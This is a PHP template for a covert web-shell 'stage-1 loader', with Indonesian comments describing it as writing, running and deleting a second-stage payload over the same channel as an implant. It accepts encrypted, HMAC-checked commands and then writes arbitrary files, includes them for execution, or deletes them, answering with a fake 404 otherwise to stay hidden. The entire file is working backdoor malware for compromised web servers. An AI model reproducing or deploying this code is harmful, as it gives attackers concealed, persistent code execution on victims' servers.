<?php
/*
 * Stage-1 loader: tulis stage2, jalankan, hapus. Kanal sama dengan implant.
 * Ops: w <path> (data di body), p <path> (include lalu exit), z <path>.
 */
$__k = ['%K1%', '%K2%', '%K3%', '%K4%'];

%COMMON%

list($__p, $__m) = __in();
if ($__p === '' || $__m === '') {
    __404();
}
$__raw = __z(strtr($__p, '-_', '+/'));
$__tag = __z(strtr($__m, '-_', '+/'));
if (strlen($__raw) < 9 || strlen($__tag) < 16) {
    __404();
}
$__nonce = substr($__raw, 0, 8);
$__ct = substr($__raw, 8);
$__key = __k($__k);
if (!hash_equals(substr(hash_hmac('sha256', $__nonce . $__ct, $__key, true), 0, 16), $__tag)) {
    __404();
}
$__j = json_decode(__x($__ct, $__nonce, $__key), true);
if (!is_array($__j) || abs(time() - (int) ($__j['t'] ?? 0)) > 300) {
    __404();
}
$__o = (string) ($__j['o'] ?? '');
$__c = (string) ($__j['c'] ?? '');
switch ($__o) {
    case 'w':
        echo @file_put_contents($__c, __z((string) ($__j['d'] ?? ''))) === false ? '[write-fail]' : '[ok]';
        break;
    case 'p':
        if (is_file($__c)) {
            include $__c;
        }
        exit;
    case 'z':
        @unlink($__c);
        echo @file_exists($__c) ? '[still-there]' : '[gone]';
        break;
    default:
        __404();
}
